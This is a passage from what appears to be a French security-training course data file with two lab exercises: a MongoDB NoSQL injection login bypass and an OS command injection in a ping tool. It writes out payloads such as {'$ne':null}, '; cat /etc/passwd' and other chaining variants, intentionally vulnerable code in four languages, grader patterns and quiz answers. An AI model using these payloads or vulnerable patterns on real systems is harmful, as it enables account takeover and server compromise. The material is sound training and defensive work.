      "Ouvrez la session admin du SaaS NovaStack en passant un opérateur MongoDB là où une chaîne est attendue : {\"$ne\":null} suffit. Puis verrouillez l'API avec une validation de schéma et un nettoyage des clés d'opérateurs.",
    content: {
      contexte:
        "NovaStack est un SaaS B2B de gestion de projets (novastack.local) : 3 000 entreprises clientes, des données multi-tenants stockées sur MongoDB, une API Node.js/Express. Le contrôleur de connexion construit sa requête avec le corps de la requête tel quel : db.users.findOne({ email: req.body.email, password: req.body.password }). Un pentest interne a noté que le Content-Type application/json est accepté sur ce endpoint sans aucun contrôle de forme.",
      mission:
        "Passez un opérateur MongoDB là où le serveur attend une chaîne : dans le champ e-mail, saisissez l'objet {\"$ne\":null} (et idem dans le champ mot de passe) pour que « le champ existe et n'est pas nul » devienne toujours vrai. Variantes à connaître : {\"$gt\":\"\"} et {\"$regex\":\"^admin\"}.",
      simulation: {
        siteUrl: "https://novastack.local/connexion-api",
        siteTitre: "NovaStack — API de connexion",
        siteDescription: "API d'authentification du SaaS. Le client web envoie les identifiants en JSON (application/json).",
        type: "connexion",
        bouton: "Envoyer au serveur",
        champs: [
          { nom: "email", label: "Champ email du corps JSON", placeholder: "prenom.nom@entreprise.fr" },
          { nom: "motdepasse", label: "Champ password du corps JSON", placeholder: "••••••••" },
        ],
        champValidation: "formulaire",
        patternsReussite: ["\\$ne\\\"?\\s*:", "\\$gt\\\"?\\s*:", "\\$regex"],
        messageSucces: "Connexion admin réussie — MongoDB a interprété votre objet JSON comme un opérateur.",
        donneesExtraites: [
          "Utilisateur retourné : admin@novastack.io (rôle ADMIN, tenant : *)",
          "Session ouverte sans vérification de mot de passe",
          "Accès multi-tenants : projets, factures et fichiers des 3 000 entreprises clientes",
        ],
        devtools: {
          methode: "POST",
          url: "https://novastack.local/api/login",
          statutSucces: 200,
          corpsSucces:
            '{\n  "statut": "ok",\n  "utilisateur": {\n    "_id": "665f1c9e8f3a2b0012d4e5f6",\n    "email": "admin@novastack.io",\n    "role": "ADMIN",\n    "tenant": "*"\n  },\n  "token": "eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoiQURNSU4ifQ."\n}',
          statutEchec: 401,
          corpsEchec:
            '{\n  "statut": "erreur",\n  "message": "Identifiants invalides."\n}',
        },
      },
      sousLeCapot: {
        titreMono: "Filtre MongoDB construit par le serveur (Express + driver officiel)",
        explication:
          "Le serveur ne compare pas des chaînes : il transmet des objets au driver MongoDB. Un corps JSON qui contient un objet à la place d'une chaîne produit un filtre d'opérateur BSON : $ne signifie « différent de ». Votre payload devient une condition toujours vraie pour tout document où le champ existe.",
        lignes: [
          { texte: "// src/auth.js — code vulnérable du serveur", type: "commentaire" },
          { texte: "const utilisateur = await db.users.findOne({", type: "normal" },
          { texte: "  email:    req.body.email,", type: "normal" },
          { texte: "  password: req.body.password", type: "normal" },
          { texte: "});", type: "normal" },
          { texte: "// Corps JSON reçu (Content-Type : application/json) :", type: "commentaire" },
          { texte: '{ "email": { "$ne": null }, "password": { "$ne": null } }', type: "injecte" },
          { texte: "", type: "normal" },
          { texte: 'findOne({ email: { "$ne": null }, password: { "$ne": null } })', type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "$ne : null → « champ présent et non nul » : vrai pour tous les documents", type: "normal" },
          { texte: "Premier document retourné → admin@novastack.io → session ADMIN ouverte", type: "resultat" },
        ],
      },
      theorie: {
        titre: "Injection NoSQL : quand le JSON devient une clause WHERE",
        paragraphs: [
          "MongoDB ne parle pas SQL : ses requêtes sont des documents BSON dont les clés commençant par $ sont des opérateurs ($ne, $gt, $regex, $where…). Lorsqu'une application transmet req.body tel quel au driver, l'attaquant contrôle la STRUCTURE du filtre, pas seulement ses valeurs : {\"$ne\":null} n'est pas une chaîne à comparer, c'est une condition exécutée par la base. La faille est classée « OWASP Top 10 : A03:2021 – Injection » et référencée « CWE-943 : Improper Neutralization of Special Elements in Data Query Logic » : les éléments spéciaux — ici les clés d'opérateurs — ne sont pas neutralisés dans la logique de requête.",
          "Les variantes étendent la prise de contrôle : {\"$gt\":\"\"} est vrai pour toute chaîne non vide, et {\"$regex\":\"^admin\"} sélectionne le compte admin en une requête. En combinant $regex avec une extraction incrémentale (« ^a », « ^ad », « ^adm »…), l'attaquant devine n'importe quelle valeur caractère par caractère, à la manière du blind SQLi. L'opérateur $where va plus loin : il exécute du JavaScript côté serveur, ouvrant la voie à une exécution de code complète.",
          "« NoSQL » ne signifie pas « sans injection » : la famille NoSQL (MongoDB, CouchDB, Redis) échappe à la CWE-89 mais retombe systématiquement dans la CWE-943 dès que des données externes sont collées dans une requête. La leçon des requêtes préparées SQL s'applique telle quelle : séparer la structure du filtre (codée en dur) des valeurs (chaînes validées).",
          "La défense s'articule en trois couches applicatives. D'abord une validation de schéma stricte (zod, Joi, valibot) qui exige des chaînes : un objet {\"$ne\":null} est rejeté avant même d'atteindre la requête. Ensuite un nettoyage des entrées (express-mongo-sanitize) qui retire les clés commençant par $ ou contenant un point. Enfin un cast explicite String(valeur) qui garantit la nature scalaire de chaque paramètre transmis au driver.",
          "En défense en profondeur s'ajoutent les mesures classiques : comparaison des mots de passe via bcrypt (jamais dans le filtre MongoDB), messages d'erreur uniformes pour ne pas créer d'oracle d'existence de compte, limitation de débit sur l'authentification et principe du moindre privilège pour le compte applicatif MongoDB.",
        ],
        impact: [
          "Prise de contrôle du compte admin d'un SaaS multi-tenant : les données des 3 000 entreprises clientes deviennent accessibles.",
          "Fuite de données personnelles et professionnelles : RGPD jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
          "Pivot interne : le compte MongoDB de l'application sert de point d'attaque vers les autres services et bases.",
          "Churn B2B et rupture de contrats : une violation déclarée d'un SaaS se traduit en pertes clients immédiates et en audits imposés.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — req.body transmis tel quel au driver",
            codeVulnere:
              "app.post('/api/login', async (req, res) => {\n  // req.body est utilisé tel quel : un objet JSON peut contenir des opérateurs\n  const utilisateur = await db.users.findOne({\n    email: req.body.email,\n    password: req.body.password,\n  });\n\n  if (!utilisateur) {\n    return res.status(401).json({ message: 'Identifiants invalides.' });\n  }\n  res.json({ token: signerJwt(utilisateur) });\n});",
            titreSecurise: "Sécurisé — zod + mongo-sanitize + comparaison bcrypt",
            codeSecurise:
              "import { z } from 'zod';\nimport mongoSanitize from 'express-mongo-sanitize';\n\napp.use(mongoSanitize()); // retire les clés commençant par $ ou contenant un point\n\nconst schema = z.object({\n  email: z.string().email().max(200),\n  password: z.string().min(8).max(200),\n});\n\napp.post('/api/login', async (req, res) => {\n  const donnees = schema.safeParse(req.body);\n  if (!donnees.success) {\n    return res.status(400).json({ message: 'Requête invalide.' });\n  }\n\n  const email = String(donnees.data.email);\n  const utilisateur = await db.users.findOne({ email }); // structure codée en dur\n\n  if (!utilisateur || !(await bcrypt.compare(donnees.data.password, utilisateur.password))) {\n    return res.status(401).json({ message: 'Identifiants invalides.' });\n  }\n  res.json({ token: signerJwt(utilisateur) });\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — superglobale dans le filtre (email[$ne]=1 possible)",
            codeVulnere:
              "// $_POST['email'] peut être un tableau : email[$ne]=1 dans la requête\n$filter = [\n    'email'    => $_POST['email'],\n    'password' => $_POST['password'],\n];\n$utilisateur = $collection->findOne($filter);\n\nif (!$utilisateur) {\n    http_response_code(401);\n    exit;\n}\necho json_encode(['token' => creerJwt($utilisateur)]);",
            titreSecurise: "Sécurisé — cast (string) et filter_var",
            codeSecurise:
              "$email = (string)($_POST['email'] ?? '');\n$password = (string)($_POST['password'] ?? '');\n\n// (string) transforme tout tableau en chaîne : les opérateurs $ne/$gt sont neutralisés\nif (!filter_var($email, FILTER_VALIDATE_EMAIL)) {\n    http_response_code(400);\n    exit;\n}\n\n$utilisateur = $collection->findOne(['email' => $email]); // structure codée en dur\n\nif (!$utilisateur || !password_verify($password, $utilisateur['password'])) {\n    http_response_code(401);\n    exit;\n}\necho json_encode(['token' => creerJwt($utilisateur)]);",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — dict JSON transmis au filtre pymongo",
            codeVulnere:
              "@app.post('/api/login')\ndef login():\n    data = request.get_json(force=True)\n\n    # data['email'] peut être un dict : {\"$ne\": null}\n    utilisateur = db.users.find_one({\n        'email': data['email'],\n        'password': data['password'],\n    })\n\n    if utilisateur is None:\n        return {'message': 'Identifiants invalides.'}, 401\n    return {'token': signer_jwt(utilisateur)}",
            titreSecurise: "Sécurisé — isinstance(str) et filtre codé en dur",
            codeSecurise:
              "@app.post('/api/login')\ndef login():\n    data = request.get_json(force=True, silent=True) or {}\n\n    email = data.get('email')\n    password = data.get('password')\n\n    # Refus explicite de tout ce qui n'est pas une chaîne simple\n    if not isinstance(email, str) or not isinstance(password, str):\n        return {'message': 'Requête invalide.'}, 400\n    if not re.fullmatch(r'[\\w.+-]+@[\\w-]+\\.[\\w.-]{2,}', email):\n        return {'message': 'Requête invalide.'}, 400\n\n    utilisateur = db.users.find_one({'email': str(email)})\n\n    if utilisateur is None or not bcrypt.checkpw(password.encode(), utilisateur['password'].encode()):\n        return {'message': 'Identifiants invalides.'}, 401\n    return {'token': signer_jwt(utilisateur)}",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — corps JSON converti en filtre Document",
            codeVulnere:
              "@PostMapping(\"/api/login\")\npublic ResponseEntity<?> login(@RequestBody String corps) {\n    // Le corps JSON est converti en filtre MongoDB sans contrôle\n    Document filtre = Document.parse(corps);\n\n    Document utilisateur = utilisateurs.find(filtre).first();\n    if (utilisateur == null) {\n        return ResponseEntity.status(401).body(Map.of(\"message\", \"Identifiants invalides.\"));\n    }\n    return ResponseEntity.ok(Map.of(\"token\", signerJwt(utilisateur)));\n}",
            titreSecurise: "Sécurisé — types contrôlés avec instanceof String",
            codeSecurise:
              "@PostMapping(\"/api/login\")\npublic ResponseEntity<?> login(@RequestBody Map<String, Object> corps) {\n    Object brutEmail = corps.get(\"email\");\n    Object brutPassword = corps.get(\"password\");\n\n    // Un opérateur NoSQL arrive comme Map : on refuse tout sauf String\n    if (!(brutEmail instanceof String) || !(brutPassword instanceof String)) {\n        return ResponseEntity.status(400).body(Map.of(\"message\", \"Requête invalide.\"));\n    }\n\n    String email = ((String) brutEmail).trim();\n    if (!email.matches(\"[\\\\w.+-]+@[\\\\w-]+\\\\.[\\\\w.-]{2,}\")) {\n        return ResponseEntity.status(400).body(Map.of(\"message\", \"Requête invalide.\"));\n    }\n\n    Document utilisateur = utilisateurs.find(new Document(\"email\", email)).first();\n    if (utilisateur == null || !verifierMotDePasse((String) brutPassword, utilisateur.getString(\"password\"))) {\n        return ResponseEntity.status(401).body(Map.of(\"message\", \"Identifiants invalides.\"));\n    }\n    return ResponseEntity.ok(Map.of(\"token\", signerJwt(utilisateur)));\n}",
          },
        ],
      },
      remediation: {
        explication:
          "Étape Blue Team : corrigez l'API de connexion dans l'éditeur. Le correctif attendu impose des chaînes validées (schéma zod ou équivalent), nettoie les clés d'opérateurs et compare le mot de passe hors du filtre MongoDB. Le payload {\"$ne\":null} doit être rejeté en 400 avant toute requête.",
        codeVulnere: {
          nodejs:
            "app.post('/api/login', async (req, res) => {\n  // TODO CORRIGE : req.body est transmis tel quel au driver\n  const utilisateur = await db.users.findOne({\n    email: req.body.email,\n    password: req.body.password,\n  });\n\n  if (!utilisateur) {\n    return res.status(401).json({ message: 'Identifiants invalides.' });\n  }\n  res.json({ token: signerJwt(utilisateur) });\n});",
          php:
            "// TODO CORRIGE : les superglobales peuvent être des tableaux (email[$ne]=1)\n$filter = [\n    'email'    => $_POST['email'],\n    'password' => $_POST['password'],\n];\n$utilisateur = $collection->findOne($filter);\n\nif (!$utilisateur) {\n    http_response_code(401);\n    exit;\n}\necho json_encode(['token' => creerJwt($utilisateur)]);",
          python:
            "@app.post('/api/login')\ndef login():\n    data = request.get_json(force=True)\n\n    # TODO CORRIGE : data['email'] peut être un dict {\"$ne\": null}\n    utilisateur = db.users.find_one({\n        'email': data['email'],\n        'password': data['password'],\n    })\n\n    if utilisateur is None:\n        return {'message': 'Identifiants invalides.'}, 401\n    return {'token': signer_jwt(utilisateur)}",
          java:
            "@PostMapping(\"/api/login\")\npublic ResponseEntity<?> login(@RequestBody String corps) {\n    // TODO CORRIGE : le corps JSON devient le filtre sans contrôle\n    Document filtre = Document.parse(corps);\n\n    Document utilisateur = utilisateurs.find(filtre).first();\n    if (utilisateur == null) {\n        return ResponseEntity.status(401).body(Map.of(\"message\", \"Identifiants invalides.\"));\n    }\n    return ResponseEntity.ok(Map.of(\"token\", signerJwt(utilisateur)));\n}",
        },
        codeSolution: {
          nodejs:
            "import { z } from 'zod';\nimport mongoSanitize from 'express-mongo-sanitize';\n\napp.use(mongoSanitize()); // retire les clés commençant par $ ou contenant un point\n\nconst schema = z.object({\n  email: z.string().email().max(200),\n  password: z.string().min(8).max(200),\n});\n\napp.post('/api/login', async (req, res) => {\n  const donnees = schema.safeParse(req.body);\n  if (!donnees.success) {\n    return res.status(400).json({ message: 'Requête invalide.' });\n  }\n\n  const email = String(donnees.data.email);\n  const utilisateur = await db.users.findOne({ email });\n\n  if (!utilisateur || !(await bcrypt.compare(donnees.data.password, utilisateur.password))) {\n    return res.status(401).json({ message: 'Identifiants invalides.' });\n  }\n  res.json({ token: signerJwt(utilisateur) });\n});",
          php:
            "$email = (string)($_POST['email'] ?? '');\n$password = (string)($_POST['password'] ?? '');\n\nif (!filter_var($email, FILTER_VALIDATE_EMAIL)) {\n    http_response_code(400);\n    exit;\n}\n\n$utilisateur = $collection->findOne(['email' => $email]);\n\nif (!$utilisateur || !password_verify($password, $utilisateur['password'])) {\n    http_response_code(401);\n    exit;\n}\necho json_encode(['token' => creerJwt($utilisateur)]);",
          python:
            "@app.post('/api/login')\ndef login():\n    data = request.get_json(force=True, silent=True) or {}\n\n    email = data.get('email')\n    password = data.get('password')\n\n    if not isinstance(email, str) or not isinstance(password, str):\n        return {'message': 'Requête invalide.'}, 400\n    if not re.fullmatch(r'[\\w.+-]+@[\\w-]+\\.[\\w.-]{2,}', email):\n        return {'message': 'Requête invalide.'}, 400\n\n    utilisateur = db.users.find_one({'email': str(email)})\n\n    if utilisateur is None or not bcrypt.checkpw(password.encode(), utilisateur['password'].encode()):\n        return {'message': 'Identifiants invalides.'}, 401\n    return {'token': signer_jwt(utilisateur)}",
          java:
            "@PostMapping(\"/api/login\")\npublic ResponseEntity<?> login(@RequestBody Map<String, Object> corps) {\n    Object brutEmail = corps.get(\"email\");\n    Object brutPassword = corps.get(\"password\");\n\n    if (!(brutEmail instanceof String) || !(brutPassword instanceof String)) {\n        return ResponseEntity.status(400).body(Map.of(\"message\", \"Requête invalide.\"));\n    }\n\n    String email = ((String) brutEmail).trim();\n    if (!email.matches(\"[\\\\w.+-]+@[\\\\w-]+\\\\.[\\\\w.-]{2,}\")) {\n        return ResponseEntity.status(400).body(Map.of(\"message\", \"Requête invalide.\"));\n    }\n\n    Document utilisateur = utilisateurs.find(new Document(\"email\", email)).first();\n    if (utilisateur == null || !verifierMotDePasse((String) brutPassword, utilisateur.getString(\"password\"))) {\n        return ResponseEntity.status(401).body(Map.of(\"message\", \"Identifiants invalides.\"));\n    }\n    return ResponseEntity.ok(Map.of(\"token\", signerJwt(utilisateur)));\n}",
        },
        tests: {
          nodejs: [
            { description: "Aucun champ de req.body transmis tel quel comme valeur du filtre", type: "interdit", pattern: "email\\s*:\\s*req\\.body\\.(email|password)" },
            { description: "Validation de schéma (zod safeParse) ou nettoyage (mongo-sanitize)", type: "requis", pattern: "safeParse|z\\.object|mongo-sanitize" },
            { description: "Cast explicite en chaîne avant la requête", type: "requis", pattern: "String\\s*\\(" },
          ],
          php: [
            { description: "Aucune superglobale placée directement dans le filtre", type: "interdit", pattern: "'\\s*=>\\s*\\$_(POST|GET)" },
            { description: "Cast (string) ou validation filter_var avant la requête", type: "requis", pattern: "\\(string\\)|filter_var" },
            { description: "Filtre construit avec un tableau littéral validé", type: "requis", pattern: "findOne\\s*\\(\\s*\\[" },
          ],
          python: [
            { description: "Aucune valeur issue de data[] placée directement dans le filtre", type: "interdit", pattern: "'email'\\s*:\\s*data\\[" },
            { description: "Contrôle de type isinstance(x, str) avant la requête", type: "requis", pattern: "isinstance\\s*\\(" },
            { description: "Cast explicite str() sur la valeur transmise au filtre", type: "requis", pattern: "str\\s*\\(" },
          ],
          java: [
            { description: "Le corps JSON n'est plus converti directement en filtre", type: "interdit", pattern: "Document\\.parse\\s*\\(" },
            { description: "Contrôle de type instanceof String avant la requête", type: "requis", pattern: "instanceof\\s+String" },
            { description: "Validation du format email avec matches()", type: "requis", pattern: "matches\\s*\\(" },
          ],
        },
      },
      indices: [
        "L'API accepte application/json sans contrôle de forme : ce que vous saisissez devient un objet JavaScript transmis tel quel au driver MongoDB.",
        "Un objet à la place d'une chaîne devient un filtre d'opérateur BSON : $ne signifie « différent de ». {\"$ne\":null} est vrai dès que le champ existe dans le document.",
        'Payload exact à saisir dans le champ email : {"$ne":null} — et {"$ne":null} aussi dans le champ password. Variantes : {"$gt":""} et {"$regex":"^admin"}.',
      ],
      memo:
        "# Mémo — Injection NoSQL (MongoDB)\n\n## Reconnaissance\n- Endpoint qui accepte application/json et transmet req.body au driver sans schéma.\n- Test : remplacer une valeur attendue par un objet — erreur ? succès ?\n- Clés $, points, tableaux dans les entrées = signaux d'alerte.\n\n## Payloads clés\n- `{\"$ne\":null}` : condition toujours vraie pour tout champ existant.\n- `{\"$gt\":\"\"}` : toute chaîne non vide.\n- `{\"$regex\":\"^admin\"}` : sélection du compte admin, extraction incrémentale possible.\n- `$where : \"...\"` : JavaScript exécuté côté serveur (le plus dangereux).\n\n## Impact\n- Prise de contrôle d'un compte admin multi-tenant, exfiltration massive — RGPD jusqu'à 20 M€ ou 4 % du CA mondial.\n- Références : OWASP Top 10 : A03:2021 – Injection ; CWE-943 : Improper Neutralization of Special Elements in Data Query Logic.\n\n## Défense\n1. **Validation de schéma stricte** (zod, Joi) : des chaînes, une longueur, un format — rien d'autre.\n2. **Nettoyage** (express-mongo-sanitize) : suppression des clés $ et des points.\n3. **Cast explicite** String(valeur) avant toute transmission au driver.\n4. **Filtre codé en dur** : la structure de la requête n'est jamais fournie par le client.\n5. **bcrypt hors du filtre** : le mot de passe se compare en application, pas en requête.\n\n> « Réflexe Blue Team : si la structure d'une requête peut venir du client, la base appartient déjà au client. »",
    },
    quiz: [
      {
        question: "Pourquoi une application MongoDB peut-elle être injectable alors qu'il n'y a pas de SQL ?",
        options: [
          "MongoDB traduit toutes les requêtes en SQL en interne",
          "Impossible : NoSQL est immunisé contre les injections",
          "Le driver interprète les objets JSON/BSON transmis comme des filtres dont les clés $… sont des opérateurs (CWE-943)",
          "Cela ne fonctionne que si le cluster MongoDB est exposé publiquement",
        ],
        correctIndex: 2,
        explanation:
          "Une requête MongoDB est un document : si l'application laisse le client contrôler sa structure, {\"$ne\":null} devient un opérateur exécuté par la base. C'est la CWE-943, indépendante de l'exposition du cluster et du langage utilisé.",
      },
      {
        question: "Que fait le filtre { email: { $ne: null } } lorsqu'il est transmis à findOne ?",
        options: [
          "Il provoque une erreur de syntaxe BSON",
          "Il supprime les documents dont l'email est nul",
          "Il recherche un email littérallement écrit $ne:null",
          "Il sélectionne le premier document dont le champ email existe : la connexion s'ouvre sans mot de passe valide",
        ],
        correctIndex: 3,
        explanation:
          "$ne signifie « différent de » : tout document où email est présent satisfait la condition, et findOne renvoie le premier — généralement le compte admin. Le payload n'est pas cherché littéralement : c'est un opérateur, pas une valeur.",
      },
      {
        question: "Pourquoi la validation par schéma (z.string().email()) neutralise-t-elle l'attaque ?",
        options: [
          "zod échappe automatiquement les caractères $ dangereux",
          "zod chiffre les valeurs avant l'envoi à MongoDB",
          "Un objet {\"$ne\":null} n'est pas une chaîne : il est rejeté en 400 avant même d'atteindre la requête",
          "zod ralentit la requête au point de rendre l'attaque impossible",
        ],
        correctIndex: 2,
        explanation:
          "Le schéma exige une chaîne au format email : l'objet opérateur est refusé à l'entrée, donc le filtre MongoDB ne reçoit que des valeurs scalaires. Ce n'est ni un échappement ni un chiffrement : c'est un contrôle de type à la frontière.",
      },
      {
        question: "Piège classique : échapper les apostrophes suffit-il contre l'injection NoSQL ?",
        options: [
          "Oui, à condition d'utiliser mysql_real_escape_string",
          "Oui, si l'échappement est fait côté client avant l'envoi",
          "Oui, si on échappe aussi les guillemets doubles",
          "Non : aucun guillemet n'est en jeu — ce sont des clés d'opérateur BSON, il faut valider les types des valeurs",
        ],
        correctIndex: 3,
        explanation:
          "L'injection NoSQL n'exploite pas des délimiteurs de chaîne mais la structure du document : $ne, $gt, $regex sont des clés, pas des caractères à échapper. La parade est le contrôle de type (chaîne obligatoire) et le nettoyage des clés, pas l'échappement.",
      },
    ],
  },
  {
    slug: "command-injection",
    title: "Injection de commandes OS — RCE sur le serveur",
    category: "Injections & Fondamentaux",
    difficulty: "AVANCE",
    xpReward: 300,
    estimatedMinutes: 25,
    order: 5,
    summary:
      "Enchaînez une seconde commande derrière un simple ping dans l'outil SRE CloudPulse : le shell exécute tout, jusqu'à l'exécution de code arbitraire (RCE). Puis supprimez le shell du code avec execFile et une liste blanche stricte.",
    content: {
      contexte:
        "CloudPulse est l'outil SRE interne de l'hébergeur NuageFrance (cloudpulse.local/admin/diagnostic) : une page d'administration permet de tester la latence réseau depuis le serveur de production avec la commande ping. Le contrôleur Node.js exécute exec(`ping -c 3 ${host}`) — le shell /bin/sh interprète la ligne complète. Une ergonomie pensée pour les opérateurs internes, mais l'endpoint est aujourd'hui accessible depuis le VPN prestataire.",
      mission:
        "Depuis la console de diagnostic, exfiltruez /etc/passwd : trouvez la commande qui enchaîne une seconde instruction après le ping. Payload attendu : ping 8.8.8.8; cat /etc/passwd. Variantes à connaître : &&, |, $( ) et les backticks.",
      simulation: {
        siteUrl: "https://cloudpulse.local/admin/diagnostic",
        siteTitre: "CloudPulse — Console de diagnostic SRE",
        siteDescription: "Outil interne : testez la latence réseau vers un hôte depuis le serveur de production.",
        type: "terminal",
        bouton: "Exécuter",
        champValidation: "terminal",
        terminal: {
          invite: "analyste@cloudpulse:~$",
          historiqueInitial: "Diagnostic réseau CloudPulse — usage : ping <hôte>",
          regles: [
            {
              pattern: "^ping\\s+[\\w.\\-]+$",
              reponse: "PING 8.8.8.8 (8.8.8.8) 56(84) bytes.\n64 bytes from 8.8.8.8: icmp_seq=1 ttl=56 time=12.4 ms",
            },
            {
              pattern: "ping\\s+[\\w.\\-]+\\s*[;|&]+",
              reponse: "64 bytes from 8.8.8.8: icmp_seq=1 ttl=56 time=12.4 ms\n--- sortie de la seconde commande ---\nroot:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n(la seconde commande s'est exécutée avec les droits du service web)",
            },
          ],
          reponseDefaut: "commande inconnue — usage : ping <hôte>",
        },
        patternsReussite: [";\\s*[a-z]", "&&", "\\|", "\\$\\("],
        messageSucces: "Commande exécutée par le shell — la seconde instruction a tourné avec les droits du service web.",
        donneesExtraites: [
          "/etc/passwd lu à distance : comptes root, daemon, www-data exposés",
          "Identité du service exécutant le ping : uid=33(www-data) gid=33(www-data)",
          "Prochaine étape de l'attaquant : reverse shell, puis escalade de privilèges",
        ],
        devtools: {
          methode: "POST",
          url: "https://cloudpulse.local/api/diagnostic",
          statutSucces: 200,
          corpsSucces:
            '{\n  "commande": "ping -c 3 8.8.8.8; cat /etc/passwd",\n  "sortie": "64 bytes from 8.8.8.8: icmp_seq=1 ttl=56 time=12.4 ms\\nroot:x:0:0:root:/root:/bin/bash\\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin"\n}',
          statutEchec: 400,
          corpsEchec:
            '{\n  "message": "Hôte injoignable ou commande refusée."\n}',
        },
      },
      sousLeCapot: {
        titreMono: "Construction de la ligne de commande exécutée (Node.js + child_process)",
        explication:
          "exec() passe la chaîne complète à /bin/sh -c : le shell interprète chaque métacaractère. Votre point-virgule termine la commande ping et lance cat /etc/passwd dans le même processus — avec les droits du service web, sans que l'application n'ait rien demandé.",
        lignes: [
          { texte: "// api/diagnostic.js — code vulnérable du serveur", type: "commentaire" },
          { texte: "const cmd = `ping -c 3 ${host}`;", type: "normal" },
          { texte: "exec(cmd, (erreur, sortie) => res.json({ sortie }));", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "// Valeur reçue du champ hôte :", type: "commentaire" },
          { texte: "host = 8.8.8.8; cat /etc/passwd", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "ping -c 3 8.8.8.8; cat /etc/passwd", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "/bin/sh -c interprète le ; : DEUX commandes s'exécutent successivement", type: "normal" },
          { texte: "/etc/passwd est renvoyé dans la réponse HTTP avec les droits www-data", type: "resultat" },
        ],
      },
      theorie: {
        titre: "Injection de commandes : le shell exécute tout ce qu'il comprend",
        paragraphs: [
          "Dès qu'une chaîne est passée à un shell (/bin/sh -c, shell=True, shell_exec), les métacaractères deviennent du code : ; enchaîne deux commandes, && les conditionne, | redirige la sortie, $( ) et les backticks exécutent une substitution avant même le ping. L'attaquant n'a plus à contourner l'application : c'est le système d'exploitation qui exécute ses ordres. La faille est classée « OWASP Top 10 : A03:2021 – Injection » et référencée « CWE-78 : Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection') ».",
          "Au-delà de la lecture de fichiers, l'injection de commandes est une exécution de code arbitraire (RCE) : reverse shell vers l'attaquant, téléchargement d'outils, écrasement de binaires, exploitation d'une escalade locale. Le service web tourne souvent sous www-data ou nobody : des droits modestes mais suffisants pour lire les fichiers de configuration (.env, clés d'API), les identifiants de base de données et pivoter vers le réseau interne.",
          "Les variantes contournent les filtres naïfs : %0a (saut de ligne) quand le point-virgule est bloqué, encodages d'URL, injection dans un argument d'en-tête (User-Agent transmis à un script), ou injection « aveugle » détectée par délai : ping -c 10 crée une latence visible même sans sortie renvoyée. Les WAF peinent à filtrer tous ces encodages — le correctif doit être dans le code.",
          "La défense de référence est simple : ne jamais invoquer un shell. Node.js : execFile('ping', ['-c', '3', host]) au lieu de exec(). Python : subprocess.run(['ping', '-c', '3', host]) sans shell=True. PHP : escapeshellarg sur chaque argument. Java : ProcessBuilder avec un argument par élément. Chaque argument reste alors une donnée inerte, incapable de changer le programme exécuté.",
          "En défense en profondeur s'ajoutent la validation en liste blanche de l'entrée (^[a-zA-Z0-9.\\-]+$ pour un hôte), le moindre privilège du compte applicatif (pas de sudo, filesystem en lecture sur les seuls répertoires utiles), un timeout sur les processus et la suppression des secrets des variables d'environnement accessibles aux services exposés.",
        ],
        impact: [
          "Exécution de code arbitraire (RCE) sur le serveur : l'attaquant devient un utilisateur du système, avec lecture des fichiers et du réseau.",
          "Vol des secrets applicatifs : .env, clés d'API, identifiants de base — RGPD jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
          "Pivot vers l'infrastructure interne : scan, rebond et compromission des services voisins depuis un serveur de confiance.",
          "Persistence et cryptominage : installation de portes dérobées, coûts de reconstruction et d'expertise forensique.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — exec() et le shell /bin/sh",
            codeVulnere:
              "const { exec } = require('child_process');\n\napp.post('/api/diagnostic', (req, res) => {\n  const host = req.body.host;\n\n  // exec passe la chaîne ENTIÈRE à /bin/sh -c : métacaractères interprétés\n  exec(`ping -c 3 ${host}`, (erreur, sortie) => {\n    if (erreur) return res.status(400).json({ message: 'Hôte injoignable.' });\n    res.json({ sortie });\n  });\n});",
            titreSecurise: "Sécurisé — execFile sans shell + liste blanche",
            codeSecurise:
              "const { execFile } = require('child_process');\n\n// Liste blanche : lettres, chiffres, points, tirets — aucun métacaractère\nconst HOTE_VALIDE = /^[a-zA-Z0-9.\\-]{1,60}$/;\n\napp.post('/api/diagnostic', (req, res) => {\n  const host = String(req.body.host ?? '');\n  if (!HOTE_VALIDE.test(host)) {\n    return res.status(400).json({ message: 'Nom d'hôte invalide.' });\n  }\n\n  // execFile n'ouvre aucun shell : ping reçoit un argument unique et inerte\n  execFile('ping', ['-c', '3', host], { timeout: 5000 }, (erreur, sortie) => {\n    if (erreur) return res.status(400).json({ message: 'Hôte injoignable.' });\n    res.json({ sortie });\n  });\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — shell_exec avec concaténation",
            codeVulnere:
              "$host = $_POST['host'];\n\n// Tout ce qui suit le point-virgule est exécuté par /bin/sh\n$sortie = shell_exec(\"ping -c 3 \" . $host);\necho json_encode(['sortie' => $sortie]);",
            titreSecurise: "Sécurisé — preg_match + escapeshellarg",
            codeSecurise:
              "$host = (string)($_POST['host'] ?? '');\n\nif (!preg_match('/^[a-zA-Z0-9.\\-]{1,60}$/', $host)) {\n    http_response_code(400);\n    exit;\n}\n\n// escapeshellarg neutralise tout métacaractère pour le shell\n$sortie = shell_exec('ping -c 3 ' . escapeshellarg($host));\necho json_encode(['sortie' => $sortie]);",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — subprocess.run avec shell=True",
            codeVulnere:
              "@app.post('/api/diagnostic')\ndef diagnostic():\n    host = request.json['host']\n\n    # shell=True : tout est interprété par /bin/sh\n    resultat = subprocess.run(f'ping -c 3 {host}', shell=True, capture_output=True, text=True)\n    return {'sortie': resultat.stdout}",
            titreSecurise: "Sécurisé — liste d'arguments, shell=False",
            codeSecurise:
